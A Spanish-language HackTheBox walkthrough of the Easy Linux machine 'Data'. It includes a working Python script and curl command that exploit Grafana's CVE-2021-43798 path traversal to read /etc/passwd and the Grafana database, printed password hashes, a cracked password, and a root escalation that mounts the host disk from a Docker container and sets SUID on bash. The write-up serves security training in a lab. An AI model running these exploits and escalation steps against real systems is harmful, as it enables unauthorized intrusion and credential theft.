---
title: Data
platform: HackTheBox
difficulty: Easy
os: Linux
releaseDate: 2025-07-01
date: 2026-04-05
publishedAt: 2026-12-05
tags: [ARF, Arbitrary-File-Read, Docker, Mount, Linux, Easy, HTB]
image: ./thumb.png
imageShape: round
userRank: 1706
rating: 4.8
---

---

# Descripcion

En Data tienes que explotar un fallo de lectura arbitraria de archivos (path traversal) en una instancia de Grafana para extraer datos sensibles y hashes de contraseñas de su base de datos. Tras crackear las credenciales, entras por SSH como usuario del sistema. Desde ahí, revisas los permisos de sudo para acceder a un contenedor Docker privilegiado y, finalmente, aprovechas ese acceso para montar el disco del sistema anfitrión y obtener los privilegios de root.

---

# Enumeración

## Nmap

> Comenzamos realizando un escaneo de todos los puertos TCP para identificar los servicios expuestos en la máquina.

```bash
nmap -p- --open --min-rate 5000 -Pn -n -sS -vvv 10.129.234.47
```

![Pasted-image-20261202025637.png](./Images/Pasted-image-20261202025637.png)

Una vez identificados los puertos abiertos, vamos a realizar un segundo escaneo para obtener información más detallada sobre los servicios y sus versiones, además de ejecutar los scripts predeterminados de Nmap.

```bash
nmap -p22,3000 -sC -sV 10.129.234.47
```

![Pasted-image-20261202025642.png](./Images/Pasted-image-20261202025642.png)

## Web

Vamos a utilizar WhatWeb para identificar las tecnologías y aplicaciones web que se están ejecutando en el servicio HTTP.

```bash
whatweb http://data.htb:3000
```

![Pasted-image-20261202025646.png](./Images/Pasted-image-20261202025646.png)

- WEB

![Pasted-image-20261202025649.png](./Images/Pasted-image-20261202025649.png)

> Buscamos si existe alguna vulnerabilidad conocida en `Grafana 8.0.0` y encontramos la `CVE-2021-43798`. Esta vulnerabilidad permite realizar un `Arbitrary File Read (AFR)`, es decir, leer archivos del sistema de archivos del servidor de forma arbitraria.

# Shell como boris

## Arbitrary File Read - CVE-2021-43798

> Si consultamos el reporte de GitHub, encontraremos una lista de los plugins afectados por esta vulnerabilidad.

```text
https://github.com/grafana/grafana/security/advisories/GHSA-8pjx-jj86-j47p
```

> La vulnerabilidad aprovecha una validación incorrecta de las rutas en determinados plugins de Grafana, permitiendo utilizar técnicas de Path Traversal para acceder a archivos del sistema.
>
> Vamos a crear un pequeño script en Python que compruebe cuáles de los plugins afectados están instalados y, cuando encuentre uno disponible, intente obtener el archivo que indiquemos.

```python
import requests
import time


IP = 'data.htb' #OR DOMAIN
PORT = 3000
FILE = input("Introduce el fichero: ")

plugins = ['alertlist', 'annolist', 'barchart','bargauge','candlestick','cloudwatch','dashlist','elasticsearch','gauge','geomap','gettingstarted','grafana-azure-monitor-datasource','graph','heatmap','histogram','influxdb','jaeger','logs','loki','mssql','mysql','news','nodeGraph','opentsdb','piechart','pluginlist','postgres','prometheus','stackdriver','stat','state-timeline','status-history','table','table-old','tempo','testdata','text','timeseries','welcome','zipkin']

for plugin in plugins:
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language": "es-ES,es;q=0.9,en;q=0.8",
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1",
        "Cache-Control": "no-cache"
    }
    url = f'http://{IP}:{PORT}/public/plugins/{plugin}/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..{FILE}'
    r = requests.get(url, headers)
    if r.status_code == 200:
        print(f"[+] Plugin {plugin} instalado.")
        time.sleep(1)
        print(r.text)
        break
    else:
        print(f"[-] Plugin {plugin} no esta instalado.")
```

![Pasted-image-20261202025656.png](./Images/Pasted-image-20261202025656.png)

> Como podemos observar, conseguimos leer correctamente el archivo `/etc/passwd`, por lo que confirmamos que podemos explotar la vulnerabilidad.
>
> Ahora vamos a buscar información sobre las rutas de configuración de Grafana. Consultando su documentación oficial encontramos varios archivos que pueden resultar interesantes:

```text
https://grafana.com/docs/grafana/latest/setup-grafana/configure-grafana/
```

```text
/etc/grafana/grafana.ini
/var/lib/grafana/grafana.db
/var/log/grafana/grafana.log
```

- **Archivo `/etc/grafana/grafana.ini`**

![Pasted-image-20261202025700.png](./Images/Pasted-image-20261202025700.png)

![Pasted-image-20261202025705.png](./Images/Pasted-image-20261202025705.png)

## Recuperando contraseña de boris

> El siguiente archivo que nos interesa es `grafana.db`. Vamos a descargarlo en nuestra máquina para poder analizar su contenido. Esta vez realizaremos la petición utilizando `curl`.

```bash
curl http://data.htb:3000/public/plugins/alertlist/..%2f..%2f..%2f..%2f..%2f..%2f..%2f../var/lib/grafana/grafana.db -o grafana.db
```

![Pasted-image-20261202025709.png](./Images/Pasted-image-20261202025709.png)

- **Análisis de la base de datos**

Una vez descargada, vamos a abrir la base de datos utilizando SQLite:

```bash
sqlite3 grafana.db
```

![Pasted-image-20261202025713.png](./Images/Pasted-image-20261202025713.png)

> Primero vamos a listar las tablas disponibles para identificar dónde se almacena la información de los usuarios.

```sql
.tables
```

![Pasted-image-20261202025718.png](./Images/Pasted-image-20261202025718.png)

> Activamos la visualización de las cabeceras y consultamos el contenido de la tabla `user`.

```sql
.headers on
select * from user;
```

![Pasted-image-20261202025722.png](./Images/Pasted-image-20261202025722.png)

> Vemos que tenemos las contraseñas almacenadas mediante hashes y que, además, cada registro incluye un `salt`. Vamos a extraer los campos `login`, `password` y `salt` para trabajar con ellos.

```sql
select login.password,salt from user;
```

![Pasted-image-20261202025726.png](./Images/Pasted-image-20261202025726.png)

> Ahora vamos a guardar la información obtenida en un archivo, utilizando el formato `hash,salt` que posteriormente necesitaremos para procesar los hashes.

```text
dc6becccbb57d34daf4a4e391d2015d3350c60df3608e9e99b5291e47f3e5cd39d156be220745be3cbe49353e35f53b51da8,LCBhdtJWjl
7a919e4bbe95cf5104edf354ee2e6234efac1ca1f81426844a24c4df6131322cf3723c92164b6172e9e73faf7a4c2072f8f8,YObSoLj55S
```

![Pasted-image-20261202025730.png](./Images/Pasted-image-20261202025730.png)

> Grafana almacena las contraseñas utilizando un formato de hash que requiere un tratamiento específico. Por ello, vamos a utilizar la siguiente herramienta para convertir los hashes al formato compatible con `Hashcat`.

```text
https://github.com/iamaldi/grafana2hashcat
```

![Pasted-image-20261202025735.png](./Images/Pasted-image-20261202025735.png)

## Cracking contraseña

Una vez transformados los hashes, vamos a utilizar Hashcat junto con el diccionario `rockyou.txt` para intentar recuperar las contraseñas.

```bash
hashcat -m 10900 hash.txt --wordlist /usr/share/wordlists/rockyou.txt
```

![Pasted-image-20261202025738.png](./Images/Pasted-image-20261202025738.png)

> Conseguimos obtener la contraseña del usuario `boris`, aunque no logramos recuperar la del usuario `admin`.

```text
user: boris
pass: beautiful1
```

> Ahora vamos a probar estas credenciales para conectarnos al servidor mediante SSH.

```bash
ssh boris@10.129.234.47
```

![Pasted-image-20261202025743.png](./Images/Pasted-image-20261202025743.png)

# Shell como root

## Enumeracion

> Una vez dentro del sistema, vamos a comprobar qué comandos podemos ejecutar con privilegios de sudo.

- **Sudoers**

```bash
sudo -l
```

![Pasted-image-20261202025749.png](./Images/Pasted-image-20261202025749.png)

## Docker

> Bien, podemos ejecutar el comando `docker exec` con diferentes configuraciones. Esto nos permite ejecutar comandos dentro de los contenedores Docker.
>
> Nuestro objetivo será acceder al contenedor de Grafana. Sin embargo, necesitamos conocer su nombre o identificador y, según los permisos que tenemos, no podemos ejecutar `docker ps` para listar los contenedores activos.

![Pasted-image-20261202025753.png](./Images/Pasted-image-20261202025753.png)

> Para obtener esta información, vamos a aprovechar nuevamente la vulnerabilidad de lectura arbitraria de archivos que hemos utilizado anteriormente. En este caso, vamos a leer el archivo `/etc/hostname`, que contiene el nombre del contenedor.

![Pasted-image-20261202025757.png](./Images/Pasted-image-20261202025757.png)

> Ya tenemos el nombre del contenedor, aunque aparece abreviado. Es suficiente para identificarlo y acceder a él mediante `docker exec`.

```bash
sudo /snap/bin/docker exec -it e6ff5b1cbc85 bash
```

![Pasted-image-20261202025802.png](./Images/Pasted-image-20261202025802.png)

> Como podemos observar, hemos conseguido acceder al contenedor, pero estamos utilizando el usuario `grafana`. Esto no nos interesa, por lo que vamos a intentar acceder directamente como `root`, añadiendo el parámetro `--user root` al comando anterior.

```bash
sudo /snap/bin/docker exec -it --user root e6ff5b1cbc85 bash
```

![Pasted-image-20261202025805.png](./Images/Pasted-image-20261202025805.png)

> Ahora que estamos dentro del contenedor como `root`, vamos a comprobar qué discos y particiones tiene disponibles el sistema.

- **Información de los discos**

```bash
df -h
```

![Pasted-image-20261202025809.png](./Images/Pasted-image-20261202025809.png)

```bash
fdisk -l
```

![Pasted-image-20261202025813.png](./Images/Pasted-image-20261202025813.png)

> Vamos a probar a montar la partición `/dev/sda1` para comprobar si tenemos acceso al sistema de archivos de la máquina principal.

```bash
mkdir /mnt/test
mount /dev/sda1 /mnt/test
```

![Pasted-image-20261202025817.png](./Images/Pasted-image-20261202025817.png)

> ¡Perfecto! Hemos conseguido montar el disco de la máquina principal desde el contenedor. Esto nos proporciona acceso a su sistema de archivos.
>
> Ahora vamos a modificar los permisos del binario `/bin/bash` de la máquina principal para asignarle el bit `SUID`. De esta forma, cuando ejecutemos Bash con la opción `-p`, podremos obtener una shell con los privilegios del propietario del binario, que en este caso es `root`.

```bash
chmod +s /mnt/test/bin/bash
```

## Root

> Por último, ejecutamos Bash con la opción `-p` para mantener los privilegios efectivos.

```bash
bash -p
```

![Pasted-image-20261202025821.png](./Images/Pasted-image-20261202025821.png)